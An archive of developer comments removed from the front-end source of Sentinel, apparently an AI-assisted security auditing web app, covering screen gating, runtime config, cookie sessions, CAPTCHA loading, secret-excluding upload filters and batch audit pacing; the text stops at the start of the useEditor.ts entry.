# Sentinel - archived source comments

Every comment removed from src/, scripts/ and server.ts during the capstone comment-stripping pass, kept here for your own reference. Not the working code - the code no longer has these comments.

Files with comments: 158. Comments removed: 3214. Directive/RESUME comments left in code: 123.

## Table of contents

Browse by folder, same layout as the project itself. Click a file to jump to its comments.

- **scripts/**
  - [analyst.ts](#scriptsanalystts)
  - [doctor.ts](#scriptsdoctorts)
  - [evaluate.ts](#scriptsevaluatets)
  - [kev.ts](#scriptskevts)
  - [migrate.ts](#scriptsmigratets)
  - [model.ts](#scriptsmodelts)
  - [models.ts](#scriptsmodelsts)
  - [probe-tools.ts](#scriptsprobe-toolsts)
  - [reach.ts](#scriptsreachts)
  - [references.ts](#scriptsreferencests)
  - [resume.ts](#scriptsresumets)
  - [token.ts](#scriptstokents)
- [server.ts](#serverts)
- **src/**
  - [App.tsx](#srcapptsx)
  - **client/**
    - **01-config/**
      - [route.ts](#srcclient01-configroutets)
      - [runtime.ts](#srcclient01-configruntimets)
    - **02-session/**
      - [useAuthSession.ts](#srcclient02-sessionuseauthsessionts)
      - [useCaptcha.ts](#srcclient02-sessionusecaptchats)
    - **03-files/**
      - [upload-filters.ts](#srcclient03-filesupload-filtersts)
      - [useFileWorkspace.ts](#srcclient03-filesusefileworkspacets)
    - **04-audit/**
      - [useAuditRunner.ts](#srcclient04-audituseauditrunnerts)
      - [useCostPreview.ts](#srcclient04-auditusecostpreviewts)
      - [useEditor.ts](#srcclient04-audituseeditorts)
    - **05-history/**
      - [useAuditHistory.ts](#srcclient05-historyuseaudithistoryts)
    - **06-tools/**
      - [useCliRunner.ts](#srcclient06-toolsuseclirunnerts)
      - [useUrlScan.ts](#srcclient06-toolsuseurlscants)
    - **07-screens/**
      - [ErrorBoundary.tsx](#srcclient07-screenserrorboundarytsx)
      - [GateScreens.tsx](#srcclient07-screensgatescreenstsx)
      - [NotFound.tsx](#srcclient07-screensnotfoundtsx)
      - [Privacy.tsx](#srcclient07-screensprivacytsx)
    - **08-components/**
      - [AppHeader.tsx](#srcclient08-componentsappheadertsx)
      - [CliPanel.tsx](#srcclient08-componentsclipaneltsx)
      - [ConsoleStrip.tsx](#srcclient08-componentsconsolestriptsx)
      - [DevicePanel.tsx](#srcclient08-componentsdevicepaneltsx)
      - [FileExplorer.tsx](#srcclient08-componentsfileexplorertsx)
      - [HistoryPanel.tsx](#srcclient08-componentshistorypaneltsx)
      - [OperatorTerminal.tsx](#srcclient08-componentsoperatorterminaltsx)
      - [PayloadEditor.tsx](#srcclient08-componentspayloadeditortsx)
      - [PayloadToolbar.tsx](#srcclient08-componentspayloadtoolbartsx)
      - [ReportPanel.tsx](#srcclient08-componentsreportpaneltsx)
      - [Telemetry.tsx](#srcclient08-componentstelemetrytsx)
      - [TerminalOverlay.tsx](#srcclient08-componentsterminaloverlaytsx)
      - [UrlScanPanel.tsx](#srcclient08-componentsurlscanpaneltsx)
    - **09-brand/**
      - [KanaimaMark.tsx](#srcclient09-brandkanaimamarktsx)
  - **components/**
    - [AuthGate.tsx](#srccomponentsauthgatetsx)
  - [constants.ts](#srcconstantsts)
  - **eval/**
    - [corpus.ts](#srcevalcorpusts)
    - [corroboration-lift.ts](#srcevalcorroboration-liftts)
    - [detect-corpus.ts](#srcevaldetect-corpusts)
    - [host-corpus.ts](#srcevalhost-corpusts)
    - [metrics.ts](#srcevalmetricsts)
  - **flipper/**
    - [captures.ts](#srcflippercapturests)
    - [flipper-proto.d.ts](#srcflipperflipper-protodts)
    - [framing.ts](#srcflipperframingts)
    - [proto-loader.ts](#srcflipperproto-loaderts)
    - [rpc.ts](#srcflipperrpcts)
    - [screen.ts](#srcflipperscreents)
    - [webserial.ts](#srcflipperwebserialts)
  - **lib/**
    - [allocate.ts](#srcliballocatets)
    - [auth-client.ts](#srclibauth-clientts)
    - [corroborate.ts](#srclibcorroboratets)
    - [cvss.ts](#srclibcvssts)
    - [estimate.ts](#srclibestimatets)
    - [features.ts](#srclibfeaturests)
    - [gravity.ts](#srclibgravityts)
    - [id.ts](#srclibidts)
    - [references.ts](#srclibreferencests)
    - [risk.ts](#srclibriskts)
    - [rule-citations.ts](#srclibrule-citationsts)
    - [statistics.ts](#srclibstatisticsts)
  - [main.tsx](#srcmaintsx)
  - **mcp/**
    - [client.ts](#srcmcpclientts)
    - [index.ts](#srcmcpindexts)
  - **server/**
    - **01-config/**
      - [env.ts](#srcserver01-configenvts)
      - [limits.ts](#srcserver01-configlimitsts)
      - [models.ts](#srcserver01-configmodelsts)
    - **02-data/**
      - [fingerprint.ts](#srcserver02-datafingerprintts)
      - [guard-event.ts](#srcserver02-dataguard-eventts)
      - [inspection.ts](#srcserver02-datainspectionts)
      - [migrate.ts](#srcserver02-datamigratets)
      - [pool.ts](#srcserver02-datapoolts)
      - [queue.ts](#srcserver02-dataqueuets)
    - **02-observability/**
      - [siem.ts](#srcserver02-observabilitysiemts)
    - **03-detect/**
      - [dependency.ts](#srcserver03-detectdependencyts)
      - [diff.ts](#srcserver03-detectdiffts)
      - **host/**
        - [audit.ts](#srcserver03-detecthostauditts)
        - [facts.ts](#srcserver03-detecthostfactsts)
        - [packages.ts](#srcserver03-detecthostpackagests)
        - [posture.ts](#srcserver03-detecthostposturets)
      - [kev.ts](#srcserver03-detectkevts)
      - [lockfile.ts](#srcserver03-detectlockfilets)
      - [nvd.ts](#srcserver03-detectnvdts)
      - [scan-parse.ts](#srcserver03-detectscan-parsets)
      - [secret.ts](#srcserver03-detectsecretts)
    - **03-ingest/**
      - [detect.ts](#srcserver03-ingestdetectts)
      - [event.ts](#srcserver03-ingesteventts)
      - **parsers/**
        - [index.ts](#srcserver03-ingestparsersindexts)
        - [sshd.ts](#srcserver03-ingestparserssshdts)
        - [syslog.ts](#srcserver03-ingestparserssyslogts)
        - [weblog.ts](#srcserver03-ingestparsersweblogts)
      - [syslog-server.ts](#srcserver03-ingestsyslog-serverts)
    - **03-security/**
      - [captcha.ts](#srcserver03-securitycaptchats)
      - [circuit.ts](#srcserver03-securitycircuitts)
      - [commands.ts](#srcserver03-securitycommandsts)
      - [compare.ts](#srcserver03-securitycomparets)
      - [crowdsec.ts](#srcserver03-securitycrowdsects)
      - [honeypot.ts](#srcserver03-securityhoneypotts)
      - [reputation.ts](#srcserver03-securityreputationts)
      - [scanners.ts](#srcserver03-securityscannersts)
      - [ssrf.ts](#srcserver03-securityssrfts)
      - [targets.ts](#srcserver03-securitytargetsts)
      - [threats.ts](#srcserver03-securitythreatsts)
    - **04-http/**
      - [cors.ts](#srcserver04-httpcorsts)
      - [express.d.ts](#srcserver04-httpexpressdts)
      - [guards.ts](#srcserver04-httpguardsts)
      - [headers.ts](#srcserver04-httpheadersts)
      - [rate-limit.ts](#srcserver04-httprate-limitts)
      - [request.ts](#srcserver04-httprequestts)
    - **05-auth/**
      - [access.ts](#srcserver05-authaccessts)
      - [bearer.ts](#srcserver05-authbearerts)
      - [password.ts](#srcserver05-authpasswordts)
      - [session.ts](#srcserver05-authsessionts)
      - [token.ts](#srcserver05-authtokents)
    - **06-ai/**
      - [audit.ts](#srcserver06-aiauditts)
      - [budget-store.ts](#srcserver06-aibudget-storets)
      - [budget.ts](#srcserver06-aibudgetts)
      - [errors.ts](#srcserver06-aierrorsts)
      - [ladder.ts](#srcserver06-ailadderts)
      - [ledger.ts](#srcserver06-ailedgerts)
      - [providers.ts](#srcserver06-aiprovidersts)
      - [rules.ts](#srcserver06-airulests)
      - [worker.ts](#srcserver06-aiworkerts)
    - **06-github/**
      - [client.ts](#srcserver06-githubclientts)
      - [pull-request.ts](#srcserver06-githubpull-requestts)
      - [review.ts](#srcserver06-githubreviewts)
    - **07-routes/**
      - [audit.ts](#srcserver07-routesauditts)
      - [auth.ts](#srcserver07-routesauthts)
      - [batch.ts](#srcserver07-routesbatchts)
      - [budget.ts](#srcserver07-routesbudgetts)
      - [detections.ts](#srcserver07-routesdetectionsts)
      - [events.ingest.ts](#srcserver07-routeseventsingestts)
      - [events.ts](#srcserver07-routeseventsts)
      - [execute.ts](#srcserver07-routesexecutets)
      - [health.ts](#srcserver07-routeshealthts)
      - [history.ts](#srcserver07-routeshistoryts)
      - [host.audit.ts](#srcserver07-routeshostauditts)
      - [runtime.ts](#srcserver07-routesruntimets)
      - [scan.ts](#srcserver07-routesscants)
      - [url-scan.ts](#srcserver07-routesurl-scants)
      - [webhook.ts](#srcserver07-routeswebhookts)
    - **08-app/**
      - [banner.ts](#srcserver08-appbannerts)
      - [create-app.ts](#srcserver08-appcreate-appts)
      - [listen.ts](#srcserver08-applistents)
      - [shell-socket.ts](#srcserver08-appshell-socketts)
      - [shutdown.ts](#srcserver08-appshutdownts)
  - **services/**
    - [auditService.ts](#srcservicesauditservicets)
  - [types.ts](#srctypests)
  - **utils/**
    - [exportUtils.ts](#srcutilsexportutilsts)

---

## src/App.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  SENTINEL - the front end, assembled
 * ===========================================================================
 *
 *  This file used to be 1,146 lines. It is now composition only: call the
 *  hooks, decide which screen applies, and lay out the panels. If you are
 *  looking for logic, it is not here - it is in src/client/, numbered so the
 *  directory listing is the table of contents.
 *
 *      C1  config      what the server says this caller may do
 *      C2  session     who is signed in
 *      C3  files       the uploaded folder, and what gets filtered out
 *      C4  audit       editor state, running audits, cost preview
 *      C5  history     past reports, grouped into sessions
 *      C6  tools       URL scan and CLI runner
 *      C7  screens     full-page states that replace the app
 *      C8  components  the panels
 *
 *  START HERE:  src/client/README.md  maps "I want to change X" to the file
 *  that owns X.
 *
 *  THE THREE GATES BELOW ARE ORDERED, AND THE ORDER MATTERS
 *    1. no client config  ->  explain (this one is unrecoverable at runtime)
 *    2. still loading     ->  spinner
 *    3. login required    ->  AuthGate
 *  Each depends on the previous having passed, so none may be reordered.
 */
```

**Line 64** 

```
// WHICH SCREEN, DECIDED BEFORE ANYTHING EXPENSIVE RUNS.
```

**Line 65** 

```
//
```

**Line 66** 

```
//   The privacy page and the 404 need no session, no runtime config and no
```

**Line 67** 

```
//   workspace, and mounting those for a mistyped URL would fetch and
```

**Line 68** 

```
//   allocate for a screen that shows none of it. React requires hooks to
```

**Line 69** 

```
//   run unconditionally, so the hooks below still execute - what this
```

**Line 70** 

```
//   controls is what renders, and the early returns sit directly after the
```

**Line 71** 

```
//   hook list for that reason.
```

**Line 74** 

```
// The back button has to work, or pushState has made the address bar lie.
```

**Line 97** 

```
// maxPayload is 0 until the server answers; nothing renders until then.
```

**Line 100** 

```
// Pricing is served only to operators (server 7.5). Null means "no numbers",
```

**Line 101** 

```
// and every cost display is conditional on it.
```

**Line 111** 

```
// THE CHALLENGE, AND WHO IS ASKED FOR ONE.
```

**Line 112** 

```
//
```

**Line 113** 

```
//   The server challenges anonymous demo traffic only (3.16), so an
```

**Line 114** 

```
//   operator is never asked. The site key is withheld from them here as
```

**Line 115** 

```
//   well as ignored there, which means the widget's script is not even
```

**Line 116** 

```
//   fetched on the machine of somebody who has already signed in.
```

**Line 119** 

```
// A fresh token per request. Failing to obtain one must not silently send
```

**Line 120** 

```
// the request without it - the server would refuse, with a message far less
```

**Line 121** 

```
// useful than the one the challenge itself produced.
```

**Line 149** 

```
// -------------------------------------------------------------------------
```

**Line 150** 

```
// Gate 0: a different page entirely. Neither of these needs to know who is
```

**Line 151** 

```
// signed in, so they answer before the loading gate rather than after it -
```

**Line 152** 

```
// a privacy policy that makes you wait for a session check is a privacy
```

**Line 153** 

```
// policy somebody closes.
```

**Line 154** 

```
// -------------------------------------------------------------------------
```

**Line 159** 

```
// -------------------------------------------------------------------------
```

**Line 160** 

```
// Gate 1: no client config. See C7.1 - this used to be a blank white page.
```

**Line 161** 

```
// -------------------------------------------------------------------------
```

**Line 163** 

```
// -------------------------------------------------------------------------
```

**Line 164** 

```
// Gate 2: still finding out who we are and what we may do.
```

**Line 165** 

```
// -------------------------------------------------------------------------
```

**Line 168** 

```
// -------------------------------------------------------------------------
```

**Line 169** 

```
// Gate 3: login. In demo mode it is OFFERED, not required - a visitor should
```

**Line 170** 

```
// reach the tool without creating an account.
```

**Line 171** 

```
// -------------------------------------------------------------------------
```

**Line 185** 

```
// The Device panel gates itself on a session (its own message), so no tab
```

**Line 186** 

```
// needs to disappear underneath a selection any more; the CLI moved behind
```

**Line 187** 

```
// the shield overlay entirely.
```

**Line 245** 

```
/* command bar - full width, the cockpit's controls */
```

**Line 280** 

```
/* the cockpit: TREE | SOURCE | FINDINGS. Stacks on a phone, three
          columns from lg up. The whole band scrolls on mobile; on desktop each
          panel scrolls inside its own frame. */
```

**Line 290** 

```
/* the one animation: a gold scanline that sweeps once per run */
```

**Line 299** 

```
/* TREE - only when there is a file workspace to browse */
```

**Line 346** 

```
/* SOURCE - the payload editor, the URL panel, or the CLI panel */
```

**Line 373** 

```
// text already carries the Flipper context/preamble (F.6).
```

**Line 389** 

```
/* FINDINGS - the ranked report, or the history */
```

**Line 454** 

```
// The interactive shell (8.5) is its own switch, so the overlay is
```

**Line 455** 

```
// available if EITHER the scanner runner or the shell is on.
```

**Line 473** 

```
/*
        The challenge needs somewhere to draw, even though it usually draws
        nothing: configured interaction-only, a visitor Cloudflare already
        trusts is never shown a puzzle. It sits at the end of the document so
        that when a puzzle IS shown it appears over the work rather than
        pushing the layout around mid-audit.
      */
```

## src/client/01-config/route.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C1.2  ROUTES - three of them, and no router
 * ===========================================================================
 *
 *  WHY THERE IS NO ROUTING LIBRARY
 *    This application has one screen. It gained two more - a privacy page and
 *    a not-found page - and neither is part of the workflow: you arrive at
 *    them from a link or a typo and you leave again.
 *
 *    react-router would add a dependency, a provider component, and a second
 *    place where the list of valid paths lives, to express what fits in the
 *    switch below. The rule this project applies to every dependency is
 *    whether it earns the cost of being there, and for three static paths it
 *    does not.
 *
 *    THE POINT AT WHICH THAT STOPS BEING TRUE is worth naming so nobody has
 *    to guess: a route that takes a parameter (an audit id in the URL), or
 *    one that needs history and a back button to work properly. Either of
 *    those is a router. Add it then, not before.
 *
 *  WHY UNKNOWN IS AN EXPLICIT ROUTE RATHER THAN A FALLBACK TO HOME
 *    The server serves index.html for every unrecognised path so that a hard
 *    refresh works (8.1). That is correct, and it meant a mistyped URL
 *    silently loaded the whole application as though the address had been
 *    right. Returning "unknown" here is what lets the interface say so.
 */
```

**Line 30** 

```
/**
 * Resolve a pathname to one of the three screens.
 *
 * A trailing slash is not a different page, and neither is a difference in
 * case: somebody typing /Privacy has not made a mistake worth a 404.
 */
```

**Line 44** 

```
/**
 * Move to a path without a full page load.
 *
 * pushState updates the address bar and the history entry, so the browser
 * back button returns where it should. The caller re-renders; nothing here
 * knows about React.
 */
```

## src/client/01-config/runtime.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C1.1  RUNTIME CONFIG - let the server tell the UI how to behave
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Fetches GET /api/runtime and hands the answer to the whole app.
 *
 *  WHY THE UI ASKS INSTEAD OF ASSUMING
 *    Whether login is required, whether the CLI tab should exist, and how big
 *    a payload is allowed are all SERVER decisions. If the UI hardcoded them
 *    it would show buttons the server refuses, and a user would hit an error
 *    where they should have seen nothing at all.
 *
 *  WHY IT REFETCHES ON SESSION CHANGE
 *    Operator status is derived from the token. Log in, and the cost fields
 *    appear; log out, and they must vanish.
 *
 *  THE COST FIELDS ARE OPTIONAL FOR A REASON
 *    Everything below isOperator is served ONLY to allowlisted operators. For
 *    everyone else these are undefined, and the UI must render without them -
 *    a public demo should not publish what it costs its owner to run.
 */
```

**Line 33** 

```
/**
   * Null when no challenge is configured, which is the default and the state
   * of every offline install. The site key is public by design; it is served
   * here rather than built into the bundle so one build runs anywhere (7.5).
   */
```

**Line 39** 

```
/** Fields below are served only to operators. */
```

**Line 40** 

```
/** The terminal's UX passphrase (C8.11), set in .env; undefined pre-login. */
```

**Line 42** 

```
/** True when the interactive operator shell (8.5) is enabled server-side. */
```

**Line 55** 

```
// A response that arrives after the effect is torn down must not be
```

**Line 56** 

```
// written into state - React warns, and the value would be stale anyway.
```

**Line 60** 

```
// No Authorization header. The session is an HttpOnly cookie the
```

**Line 61** 

```
// browser attaches on its own, once credentials are asked for.
```

## src/client/02-session/useAuthSession.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C2.1  AUTH SESSION - who is signed in, from the server's point of view
 * ===========================================================================
 *
 *  WHAT CHANGED
 *    This used to hold a Supabase session object and subscribe to that
 *    library's auth state. It now asks the server, once, and remembers the
 *    answer.
 *
 *  WHY THERE IS NO TOKEN IN THIS FILE
 *    There cannot be. The session lives in an HttpOnly cookie, which
 *    JavaScript is forbidden to read - so an attacker who gets a script onto
 *    the page cannot steal it either. See src/lib/auth-client.ts.
 *
 *    That is a real trade: no token also means no client-side expiry check,
 *    so the interface learns a session has ended by being told 401. That is
 *    handled where requests are made, not guessed at here.
 *
 *  WHY THERE IS NO onAuthStateChange EQUIVALENT
 *    Supabase pushed changes; this polls once on mount and after sign in or
 *    out. Sessions last eight hours and change only when this tab causes it,
 *    so a subscription would be machinery for an event that does not happen.
 *
 *  EDIT THIS FILE WHEN
 *    - a second factor is added to the sign-in flow
 *    - the interface needs to react to a session ending mid-use
 */
```

**Line 51** 

```
// A resolved promise after unmount would set state on a dead component.
```

**Line 63** 

```
// Clear locally FIRST. The server call is what actually revokes the
```

**Line 64** 

```
// session, but the interface should not sit on a signed-in screen waiting
```

**Line 65** 

```
// for a network round trip to tell it something it already decided.
```

## src/client/02-session/useCaptcha.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C2.2  THE CHALLENGE WIDGET - loaded only when the server asks for one
 * ===========================================================================
 *
 *  WHY THE SCRIPT IS NOT IN index.html
 *    Most people running Sentinel run it for themselves, with no CAPTCHA
 *    configured and frequently no internet - the Kali machine audits offline.
 *    A <script src="https://challenges.cloudflare.com/..."> in the document
 *    head would be fetched by every one of them, on every load, to power a
 *    feature they have switched off. On an offline machine it is a hanging
 *    request in front of the page.
 *
 *    So the script is injected only after GET /api/runtime says a site key
 *    exists, which is the same rule the rest of this UI follows: the server
 *    decides how the application behaves, and the front end asks (C1.1).
 *
 *  WHY THE TOKEN IS NOT KEPT IN STATE FOR LATER
 *    A Turnstile token is single use and expires in about five minutes.
 *    Holding one and reusing it produces a "timeout-or-duplicate" refusal
 *    that looks exactly like a failing CAPTCHA, so this asks for a fresh one
 *    per request instead. execute() is the whole interface: it renders a
 *    challenge, waits for it, and resolves with a token good for one call.
 *
 *  WHEN THERE IS NO CAPTCHA
 *    execute() resolves with null and callers send no header. The server, in
 *    the same configuration, is not checking for one. Nothing branches twice.
 */
```

**Line 59** 

```
/** Load the script once per page, however many hooks want it. */
```

**Line 75** 

```
// Let a later attempt retry rather than caching the failure forever:
```

**Line 76** 

```
// this fails on a dropped connection as readily as on a blocked domain.
```

**Line 87** 

```
/** True when the server asked for challenges at all. */
```

**Line 89** 

```
/** Where the widget draws itself. Render this div whenever required. */
```

**Line 91** 

```
/**
   * A token for exactly one request, or null when no CAPTCHA is configured.
   * Rejects with a message worth showing when the challenge cannot complete.
   */
```

**Line 113** 

```
// execution:"execute" with appearance:"interaction-only" means no
```

**Line 114** 

```
// visible box until a challenge is actually needed, and nothing at
```

**Line 115** 

```
// all for a visitor Cloudflare is already confident about. The point
```

**Line 116** 

```
// is to price out scripts, not to tax people with puzzles.
```

**Line 128** 

```
// Leave ready false. execute() then explains itself rather than
```

**Line 129** 

```
// hanging on a promise that will never settle.
```

**Line 156** 

```
// A stuck widget must not leave the button spinning forever. Twenty
```

**Line 157** 

```
// seconds is far longer than a challenge takes and short enough to
```

**Line 158** 

```
// fail while somebody is still watching.
```

**Line 164** 

```
// Re-rendering with fresh callbacks is how one widget serves many
```

**Line 165** 

```
// requests: each execute() installs the handlers for its own token.
```

## src/client/03-files/upload-filters.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C3.1  UPLOAD FILTERS - decide what must never reach the model
 * ===========================================================================
 *
 *  WHY THIS IS A SEPARATE, REACT-FREE FILE
 *    It is pure logic with no UI in it, so it can be reasoned about and tested
 *    on its own. Given what it protects against, that is worth the file.
 *
 *  THE BUG IT EXISTS FOR
 *    The original filter matched by EXTENSION only. Splitting a dotfile on "."
 *    yields the whole name - ".env" has "extension" ".env" - so no extension
 *    list could ever match one. The result:
 *
 *      uploading your own project folder sent your .env file, containing your
 *      database service-role key and your API keys, to a third-party AI model.
 *      As part of a security audit.
 *
 *  THREE LAYERS, EACH CATCHING WHAT THE OTHERS CANNOT
 *    1. SKIP_DIRS / SKIP_EXTS     bulk noise: dependencies, images, build output
 *    2. SKIP_NAMES / SECRET_EXTS  exact names and key material
 *    3. looksBinary()             reads the CONTENT
 *
 *    Layer 3 is the one that matters. Layers 1 and 2 are LISTS, and lists only
 *    catch what someone remembered to write down. Layer 3 asks a question
 *    about the file itself, so it catches what nobody anticipated.
 *
 *    When you build a filter, always include at least one layer that reasons
 *    from properties rather than from a list.
 *
 *  EDIT THIS FILE WHEN
 *    - a new kind of credential file should be excluded (SKIP_NAMES)
 *    - a legitimate file type is being wrongly skipped
 */
```

**Line 36** 

```
/** Directories that are never worth auditing and are usually enormous. */
```

**Line 42** 

```
/** Binary or generated formats with nothing to audit. */
```

**Line 50** 

```
/**
 * Matched by exact name rather than extension - see the header for why an
 * extension list can never catch these.
 *
 * Two different reasons to skip, both important:
 *   - OS and editor noise (.DS_Store, Thumbs.db) is binary, and produces the
 *     mojibake that first made this list necessary.
 *   - Credential files are far worse than noise.
 */
```

**Line 66** 

```
/** Private keys and keystores. */
```

**Line 71** 

```
/**
 * The per-file ceiling at UPLOAD, in bytes. It is matched to the operator audit
 * cap (MAX_PAYLOAD, 5,000,000 chars ~ 5 MB) on purpose: a file the auditor could
 * accept must not be dropped here before it ever gets there. The old 100 KB
 * value predated multi-megabyte payloads and silently skipped large but
 * legitimate source (minified bundles, generated clients, vendored single
 * files) that the audit path now handles fine. Binaries and dependency dirs are
 * still excluded by the layers above - this bound is only about size, and a
 * genuinely enormous file is still cheaper to skip than to tokenize.
 */
```

**Line 83** 

```
/**
 * Does this content read as binary?
 *
 * Binary files contain NUL bytes and a high proportion of non-printable
 * characters; no source file does. This matters beyond cosmetics - binary
 * bytes read as text become invalid sequences a provider can reject outright,
 * taking the whole request down rather than just the offending file.
 *
 * BIG-O: O(1). It samples the first 2,000 characters and stops. A 10 MB file
 * costs exactly what a 2 KB file costs, because the first paragraph already
 * tells you the answer.
 */
```

**Line 97** 

```
// NUL - never in source text
```

**Line 100** 

```
// Count control characters other than tab, newline, carriage return.
```

**Line 109** 

```
/**
 * Should this file be skipped, based on its path and size alone?
 * Content is checked separately, after the file has been read.
 */
```

**Line 123** 

```
// Catches .env.staging and any other suffix nobody listed.
```

## src/client/03-files/useFileWorkspace.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C3.2  FILE WORKSPACE - uploaded files as a browsable list
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Owns the uploaded files, which one is open, and every operation on them:
 *    upload, open, remove, clear.
 *
 *  THE DESIGN DECISION THIS FILE ENCODES
 *    A folder upload used to be CONCATENATED into one giant payload. That was
 *    wrong in two ways at once: past a few files the payload is too large for
 *    the server to accept, and there is no way to tell which finding belongs
 *    to which file.
 *
 *    Files are kept as a LIST instead, and each carries its own status and its
 *    own findings. That is what lets you click between files without losing
 *    results, and it turns the list into coverage tracking for free.
 *
 *  WHY THE UPLOAD LOOP READS FILES ONE AT A TIME
 *    file.text() is async. Reading them in sequence keeps memory bounded on a
 *    large folder; reading all of them at once would hold every file's text in
 *    memory simultaneously.
 *
 *  EDIT THIS FILE WHEN
 *    - you change what happens on upload
 *    - (to change WHICH files are accepted, edit C3.1 - that is separate on
 *      purpose, because it is pure logic and worth testing alone)
 */
```

**Line 43** 

```
/** Too large for the server to accept, so it can never be audited as-is. */
```

**Line 47** 

```
// Without this, selecting the SAME folder twice fires no change event.
```

**Line 52** 

```
/** Show a file's content, and its findings if it has already been audited. */
```

**Line 73** 

```
// Layers 1 and 2: judged from the name and size alone (C3.1).
```

**Line 81** 

```
// Layer 3: the last line of defence, judged from the content itself.
```

**Line 95** 

```
// Re-uploading the same path REPLACES it rather than duplicating.
```

**Line 128** 

```
/** Apply a patch to one file's entry. Used by the audit runner (C4.2). */
```

## src/client/04-audit/useAuditRunner.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C4.2  AUDIT RUNNER - run one audit, or run the whole folder
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Owns everything about running an audit: the in-flight flags, the money
 *    spent this run, and both entry points - one file, or all of them.
 *
 *  THE BATCH RULE THAT MATTERS
 *    Two DIFFERENT numbers are used, on purpose:
 *
 *      before each file   a worst-case ESTIMATE, to decide whether starting
 *                         this file is affordable
 *      after each file    the REAL cost the provider reported, added to the
 *                         running total
 *
 *    Using estimates for both would drift: over forty files a 20% overestimate
 *    compounds into a badly wrong total. Because admission is gated on worst
 *    case while accounting uses real spend, a run usually covers MORE files
 *    than the conservative number on the button - a pleasant surprise rather
 *    than an unpleasant one.
 *
 *  WHY IT IS SEQUENTIAL, NOT PARALLEL
 *    Whether file 12 may start depends on what files 1-11 actually cost. You
 *    cannot know that if they are all in flight at once. (The server also
 *    rate-limits audits, so parallel requests would trip that too.)
 *
 *  WHY ONE FAILURE DOES NOT ABANDON THE BATCH - BUT SOME DO
 *    A single unparseable file should not stop the other thirty-nine. But a
 *    budget or authorisation failure will hit every remaining file identically,
 *    so continuing would just produce thirty-nine more of the same error.
 *
 *  SCALE (5k users)
 *    Audits run one at a time from the BROWSER, so a 40-file batch is 40
 *    sequential round trips and the tab must stay open. For real volume, POST
 *    the batch to a server-side job queue (BullMQ/SQS) with a small worker
 *    pool and stream progress back over SSE.
 *
 *  EDIT THIS FILE WHEN
 *    - the batch needs different stop conditions
 *    - you move batching to the server
 */
```

**Line 50** 

```
/**
 * Errors that will recur identically on every remaining file, so the batch
 * should stop rather than fail the rest one by one. A 429 rate limit is NOT
 * here - that one is retryable and handled separately (below), so a big batch
 * paces itself to completion instead of stopping at the first limit.
 */
```

**Line 58** 

```
/** How many times to wait out a 429 on the same file before skipping it. */
```

**Line 60** 

```
/** Fallback pause when a 429 arrives without a Retry-After header. */
```

**Line 73** 

```
/** Present only for operators - without pricing there is nothing to project. */
```

**Line 75** 

```
/**
   * Obtain a challenge token, when this server challenges anonymous traffic.
   *
   * A FUNCTION RATHER THAN A VALUE, because a token is single use and expires
   * in minutes (3.16). Holding one in state would mean the first audit
   * succeeded and every audit after it failed with a message about a
   * duplicate token, which reads as a broken CAPTCHA rather than as a stale
   * one. Returns null where nothing is configured, and for operators, who are
   * never challenged.
   */
```

**Line 102** 

```
// -------------------------------------------------------------------------
```

**Line 103** 

```
// C4.2.1  One audit
```

**Line 104** 

```
// -------------------------------------------------------------------------
```

**Line 113** 

```
// Only attribute the result to a file when auditing that file's content.
```

**Line 122** 

```
// Keep the result ON the file, so switching away and back does not lose
```

**Line 123** 

```
// it and the list can show what has already been covered.
```

**Line 135** 

```
// -------------------------------------------------------------------------
```

**Line 136** 

```
// C4.2.2  Audit every pending file
```

**Line 137** 

```
// -------------------------------------------------------------------------
```

**Line 152** 

```
// Project ahead only when we have pricing. For a non-operator the
```

**Line 153** 

```
// server's own budget is the stop, and it says so clearly when it trips.
```

**Line 169** 

```
// Wait out a rate limit rather than abandoning the batch. On a 429 the
```

**Line 170** 

```
// server sends Retry-After, so a big batch paces itself to completion
```

**Line 171** 

```
// instead of stopping at the first limit. Only a genuinely fatal error
```

**Line 172** 

```
// (budget, auth) stops the whole run.
```

**Line 175** 

```
// One token per file, not one per batch: each is a separate request
```

**Line 176** 

```
// the server challenges separately, and a token is single use.
```

**Line 187** 

```
// Show progress as it happens rather than only at the end.
```

**Line 193** 

```
// Retryable rate limit: pause the exact time the server asked for,
```

**Line 194** 

```
// then try the SAME file again, up to a bound.
```

**Line 217** 

```
// Non-fatal (a single oversized or malformed file, or retries spent):
```

**Line 218** 

```
// mark it and move on to the next file rather than ending the run.
```

## src/client/04-audit/useCostPreview.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C4.3  COST PREVIEW - what a batch would cost, before spending anything
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Derives every number the estimator strip shows: how many files are
 *    pending, how many tokens that is, what it would cost, and how many of
 *    them the remaining run budget actually covers.
 *
 *  WHY THIS IS DERIVED, NOT STORED
 *    Every value here is a pure function of files + spend + pricing. Storing
 *    them in state would mean keeping them in sync on every change, which is
 *    exactly the class of bug that produces a UI showing a stale total.
 *    Recomputing on render is cheap and cannot drift.
 *
 *  WHY IT IMPORTS FROM src/lib/estimate
 *    That module is shared with the SERVER. An estimate the user acts on and a
 *    limit the server enforces must not disagree - if the UI said "$0.80" and
 *    the server refused at a $1.00 cap, the user would be right to be
 *    confused. Sharing the module makes that class of bug impossible.
 *
 *  NON-OPERATORS
 *    Have no pricing at all, so `showCost` is false and the UI falls back to a
 *    plain file count. The batch still runs; the server's own budget stops it.
 */
```

**Line 64** 

```
/**
   * How many pending files the budget actually covers.
   *
   * Walks the queue accumulating worst-case cost and stops at the first file
   * that would cross the budget - the same order and the same arithmetic the
   * batch runner uses, so the number on the button matches what happens.
   */
```

## src/client/04-audit/useEditor.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C4.1  EDITOR STATE - the text on screen and the report beside it
